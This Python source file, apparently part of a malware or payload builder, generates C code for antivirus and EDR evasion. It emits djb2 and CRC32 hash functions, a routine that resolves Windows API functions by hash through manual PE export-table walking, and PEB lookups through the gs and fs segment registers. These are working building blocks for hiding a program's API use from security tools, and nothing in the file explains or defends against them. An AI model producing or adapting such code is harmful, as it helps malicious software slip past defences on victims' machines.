class EvasonHelpers:
    def __init__(self, prefix="GC", hash_algo="djb2"):
        self.prefix = prefix
        self.hash_algo = hash_algo

    def generate_hash_function(self):
        p = self.prefix
        if self.hash_algo == "djb2":
            return f"""
static DWORD {p}_HashStr(const char* str) {{
    DWORD hash = 5381;
    int c;
    while ((c = *str++)) hash = ((hash << 5) + hash) + c;
    return hash;
}}
"""
        elif self.hash_algo == "crc32":
            return f"""
static DWORD {p}_Crc32Table[256];
static void {p}_InitCrc32Table(void) {{
    for (int i = 0; i < 256; i++) {{
        DWORD crc = i;
        for (int j = 0; j < 8; j++) {{
            crc = (crc >> 1) ^ ((crc & 1) ? 0xEDB88320 : 0);
        }}
        {p}_Crc32Table[i] = crc;
    }}
}}
static DWORD {p}_HashStr(const char* str) {{
    DWORD crc = 0xFFFFFFFF;
    while (*str) {{
        crc = {p}_Crc32Table[(crc ^ *str) & 0xFF] ^ (crc >> 8);
        str++;
    }}
    return crc ^ 0xFFFFFFFF;
}}
"""

    def generate_get_proc_by_hash(self):
        p = self.prefix
        return f"""
static PVOID {p}_GetProcByHash(PVOID pModule, DWORD dwHash) {{
    if (!pModule) return NULL;

    PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)pModule;
    if (pDos->e_magic != 0x5A4D) return NULL;
    if (pDos->e_lfanew > 1024 || pDos->e_lfanew < 64) return NULL;

    PIMAGE_NT_HEADERS pNt = (PIMAGE_NT_HEADERS)((PBYTE)pModule + pDos->e_lfanew);
    if (pNt->Signature != 0x4550) return NULL;

    DWORD expRva = pNt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    if (!expRva) return NULL;

    PIMAGE_EXPORT_DIRECTORY pExp = (PIMAGE_EXPORT_DIRECTORY)((PBYTE)pModule + expRva);

    PDWORD pFnArr = (PDWORD)((PBYTE)pModule + pExp->AddressOfFunctions);
    PDWORD pNmArr = (PDWORD)((PBYTE)pModule + pExp->AddressOfNames);
    PWORD pOrArr = (PWORD)((PBYTE)pModule + pExp->AddressOfNameOrdinals);

    for (DWORD i = 0; i < pExp->NumberOfNames; i++) {{
        const char* pName = (const char*)((PBYTE)pModule + pNmArr[i]);
        if ({p}_HashStr(pName) == dwHash) {{
            DWORD idx = pOrArr[i];
            return (PVOID)((PBYTE)pModule + pFnArr[idx]);
        }}
    }}
    return NULL;
}}
"""

    def generate_peb_read_x64(self):
        p = self.prefix
        return f"""
#if defined(_WIN64)
static PPEB {p}_GetPeb(void) {{
    return (PPEB)__readgsqword(0x60);
}}
#endif
"""

    def generate_peb_read_x86(self):
        p = self.prefix
        return f"""
#if !defined(_WIN64)
static PPEB {p}_GetPeb(void) {{
    return (PPEB)__readfsdword(0x30);
}}
#endif
"""
